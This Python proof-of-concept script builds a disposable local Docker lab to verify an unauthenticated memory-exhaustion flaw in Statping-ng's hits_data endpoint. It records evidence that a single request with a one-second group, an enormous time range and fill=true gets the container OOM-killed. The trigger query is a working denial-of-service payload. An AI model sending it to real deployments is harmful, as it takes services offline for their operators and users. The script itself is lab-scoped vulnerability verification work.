#!/usr/bin/env python3
"""Verify Statping-ng graph-fill memory exhaustion in a disposable local lab.

Requires Python 3 and Docker. Creates its own loopback-only container with
128 MiB memory/swap limits, sends one OOM trigger, checks recovery, and
removes the test container and anonymous volume. No external-target option.
"""
import argparse
import datetime
import http.client
import json
import pathlib
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

ADMIN_USER = "spnewlabadmin"
ADMIN_PASSWORD = "SP-New-Disposable-Lab!2026"
SENSITIVE = {"password", "token", "api_key", "api_secret", "secret_key", "session_id"}


def cmd(*args):
    return subprocess.check_output(args, text=True, stderr=subprocess.STDOUT).strip()


def require(condition, message):
    if not condition:
        raise RuntimeError(message)


def arguments(description):
    parser = argparse.ArgumentParser(description=description)
    parser.add_argument("--image", default="statping-ng:0.93.0")
    parser.add_argument("--output", default="evidence-rerun")
    return parser.parse_args()


class Lab:
    def __init__(self, candidate, args, memory_mb=128, allow_values=()):
        self.args = args
        self.output = pathlib.Path(args.output).resolve()
        self.output.mkdir(parents=True, exist_ok=True)
        self.name = candidate.lower() + "-" + uuid.uuid4().hex[:10]
        self.memory_mb = memory_mb
        self.allow_values = set(allow_values)
        self.created = False
        self.base = None
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        self.summary = {"candidate": candidate, "started_utc": self.now(),
                        "result": "NOT_COMPLETED", "image": args.image,
                        "container": self.name, "checks": {}}

    @staticmethod
    def now():
        return datetime.datetime.now(datetime.timezone.utc).isoformat()

    def scrub(self, data):
        if isinstance(data, dict):
            out = {}
            for key, value in data.items():
                if key.lower() in SENSITIVE and value and not (isinstance(value, str) and value in self.allow_values):
                    out[key] = "<REDACTED>"
                else:
                    out[key] = self.scrub(value)
            return out
        if isinstance(data, list):
            return [self.scrub(value) for value in data]
        return data

    def save_json(self, name, data):
        (self.output / name).write_text(json.dumps(self.scrub(data), indent=2) + "\n", encoding="utf-8")

    def inspect(self):
        full = json.loads(cmd("docker", "inspect", self.name))[0]
        return {"state": full["State"],
                "memory_limit_bytes": full["HostConfig"]["Memory"],
                "memory_swap_limit_bytes": full["HostConfig"]["MemorySwap"],
                "nano_cpus": full["HostConfig"]["NanoCpus"],
                "restart_policy": full["HostConfig"]["RestartPolicy"],
                "image_id": full["Image"]}

    def __enter__(self):
        environment = {"GO_ENV": "production", "SAMPLE_DATA": "false",
                       "ALLOW_REPORTS": "false", "DISABLE_COLORS": "true",
                       "AUTH_USERNAME": "", "AUTH_PASSWORD": "",
                       "STATPING_DIR": "/app", "PORT": "8080", "BASE_PATH": ""}
        args = ["docker", "run", "-d", "--name", self.name, "--no-healthcheck",
                "--memory", str(self.memory_mb) + "m", "--memory-swap", str(self.memory_mb) + "m",
                "--cpus", "1", "--restart", "no", "-p", "127.0.0.1::8080"]
        for key, value in environment.items():
            args += ["-e", key + "=" + value]
        args += [self.args.image]
        try:
            self.summary["container_id"] = cmd(*args)
            self.created = True
            self.summary["test_environment"] = environment
            self.summary["version"] = cmd("docker", "exec", self.name, "statping", "version")
            port = cmd("docker", "port", self.name, "8080/tcp").splitlines()[0]
            self.base = "http://" + port
            self.summary["base_url"] = self.base
            self.summary["limits_at_start"] = self.inspect()
            require(self.inspect()["memory_limit_bytes"] == self.memory_mb * 1024 * 1024,
                    "Expected Docker memory limit is not enforced")
            for _ in range(100):
                try:
                    with self.opener.open(self.base + "/health", timeout=1):
                        break
                except (urllib.error.URLError, TimeoutError, ConnectionError):
                    time.sleep(0.2)
            else:
                raise RuntimeError("HTTP server did not become ready")
            return self
        except Exception:
            self.__exit__(*__import__("sys").exc_info())
            raise

    def __exit__(self, typ, error, traceback):
        if error:
            self.summary["result"] = "FAILED"
            self.summary["error"] = str(error)
        if self.created:
            removal = subprocess.run(["docker", "rm", "-f", "-v", self.name], capture_output=True, text=True)
            self.summary["cleanup_succeeded"] = removal.returncode == 0
        self.summary["finished_utc"] = self.now()
        self.save_json("verification_summary.json", self.summary)
        print("RESULT=" + self.summary["result"], flush=True)

    def request(self, label, path, *, form=None, obj=None, cookie=None, timeout=15, allow_transport_error=False):
        headers = {}
        data = None
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        if obj is not None:
            data = json.dumps(obj).encode()
            headers["Content-Type"] = "application/json"
        if cookie:
            headers["Cookie"] = cookie
        req = urllib.request.Request(self.base + path, data=data, headers=headers)
        started = time.monotonic()
        status, response_headers, body, raw, transport_error = None, [], None, "", None
        try:
            try:
                response = self.opener.open(req, timeout=timeout)
            except urllib.error.HTTPError as err:
                response = err
            with response:
                status = response.code
                response_headers = list(response.headers.items())
                raw = response.read().decode("utf-8", errors="replace")
            try:
                body = json.loads(raw)
            except json.JSONDecodeError:
                pass
        except (urllib.error.URLError, TimeoutError, ConnectionError, http.client.HTTPException) as err:
            transport_error = type(err).__name__ + ": " + str(err)
        elapsed = round(time.monotonic() - started, 6)
        saved = json.dumps(self.scrub(body), indent=2) if body is not None else raw
        lines = ["# Disposable lab HTTP transcript; response secrets are redacted.",
                 req.get_method() + " " + path + " HTTP/1.1", "Host: " + self.base.split("//")[1]]
        for key, value in headers.items():
            lines.append(key + ": " + ("<REDACTED>" if key.lower() == "cookie" else value))
        if data:
            lines += ["", json.dumps(self.scrub(obj)) if obj is not None else data.decode()]
        lines += ["", "HTTP/1.1 " + str(status) if status is not None else "NO HTTP RESPONSE"]
        for key, value in response_headers:
            lines.append(key + ": " + ("<REDACTED>" if key.lower() == "set-cookie" else value))
        lines += ["", saved, "", "elapsed_seconds=" + str(elapsed)]
        if transport_error:
            lines.append("transport_error=" + transport_error)
        (self.output / (label + ".txt")).write_text("\n".join(lines) + "\n", encoding="utf-8")
        self.summary["checks"][label] = {"method": req.get_method(), "path": path,
                "http_status": status, "elapsed_seconds": elapsed,
                "cookie_supplied": bool(cookie), "authorization_supplied": False,
                "transport_error": transport_error}
        print(label + ": " + str(status) + " (" + str(elapsed) + "s)", flush=True)
        if transport_error and not allow_transport_error:
            raise RuntimeError(transport_error)
        return status, body, response_headers

    def setup(self):
        status, body, _ = self.request("01_lab_setup", "/api/setup", form={
            "project": self.summary["candidate"] + " isolated lab", "description": "Synthetic data only",
            "domain": self.base, "username": ADMIN_USER, "password": ADMIN_PASSWORD,
            "email": "sp-new-lab@example.invalid", "db_connection": "sqlite",
            "language": "en", "send_reports": "false", "newsletter": "false"})
        require(status == 200 and body.get("message") == "success", "Setup failed")

    def login(self):
        status, body, headers = self.request("02_fixture_admin_login", "/api/login", form={
            "username": ADMIN_USER, "password": ADMIN_PASSWORD})
        require(status == 200 and body.get("admin") is True and body.get("token"), "Fixture admin login failed")
        cookies = [v.split(";", 1)[0] for k, v in headers if k.lower() == "set-cookie"]
        return next((v for v in cookies if v.startswith("statping_auth=")), "statping_auth=" + body["token"])


def main():
    args = arguments(__doc__)
    with Lab("SP-NEW-02", args, memory_mb=128) as lab:
        lab.setup()
        cookie = lab.login()
        ids = []
        for public, label in [(True, "03_create_public_service"), (False, "04_create_private_service")]:
            status, body, _ = lab.request(label, "/api/services", cookie=cookie, obj={
                "name": "SP-NEW-02 " + ("public" if public else "private"),
                "type": "static", "public": public, "check_interval": 3600,
                "allow_notifications": False})
            require(status == 200 and isinstance(body, dict) and body.get("id"), "Service fixture creation failed")
            ids.append(body["id"])
        public, private = ids
        lab.summary["public_service_id"] = public
        lab.summary["private_service_id"] = private
        status, body, _ = lab.request("05_public_service_anonymous", f"/api/services/{public}")
        require(status == 200 and body.get("public") is True, "Public service not anonymous")
        huge = "group=1s&start=1&end=4102444800&fill=true"
        status, _, _ = lab.request("06_private_service_rejected", f"/api/services/{private}/hits_data?" + huge)
        require(status == 401, "Private service boundary did not reject anonymous request")
        status, body, _ = lab.request("07_small_fill_baseline", f"/api/services/{public}/hits_data?group=1h&start=1700000000&end=1700003600&fill=true")
        require(status == 200 and isinstance(body, list), "Small filled baseline failed")
        lab.summary["baseline_points"] = len(body)
        status, _, _ = lab.request("08_same_range_without_fill", f"/api/services/{public}/hits_data?group=1s&start=1&end=4102444800&fill=false")
        require(status == 200, "Same-range no-fill control failed")
        lab.summary["memory_before"] = cmd("docker", "stats", "--no-stream", "--format", "{{.MemUsage}} {{.MemPerc}}", lab.name)
        lab.save_json("09_container_before_trigger.json", lab.inspect())
        # Exactly one costly request. Never target the existing deployment.
        lab.request("10_single_unauthenticated_trigger", f"/api/services/{public}/hits_data?" + huge,
                    timeout=15, allow_transport_error=True)
        for _ in range(50):
            state = lab.inspect()
            if not state["state"]["Running"]:
                break
            time.sleep(0.1)
        lab.save_json("11_container_after_trigger.json", state)
        require(state["state"]["OOMKilled"] is True, "Container was not marked OOMKilled")
        require(state["state"]["ExitCode"] == 137 and not state["state"]["Running"], "Unexpected post-trigger state")
        lab.summary["oom_killed"] = True
        lab.summary["exit_code"] = state["state"]["ExitCode"]
        lab.summary["attack_requests_sent"] = 1
        lab.summary["hypothetical_inclusive_point_count"] = 4102444800
        # Restart the same fixture to prove instance availability can be restored.
        cmd("docker", "start", lab.name)
        # Docker may allocate a different host port when this binding is dynamic.
        lab.base = "http://" + cmd("docker", "port", lab.name, "8080/tcp").splitlines()[0]
        lab.summary["recovery_base_url"] = lab.base
        for _ in range(100):
            try:
                with lab.opener.open(lab.base + "/health", timeout=1):
                    break
            except Exception:
                time.sleep(0.1)
        status, body, _ = lab.request("12_recovery_health", "/health")
        require(status == 200 and body.get("setup") is True, "Lab instance did not recover")
        lab.summary["recovered_after_restart"] = True
        lab.summary["result"] = "VULNERABLE"


if __name__ == "__main__":
    main()
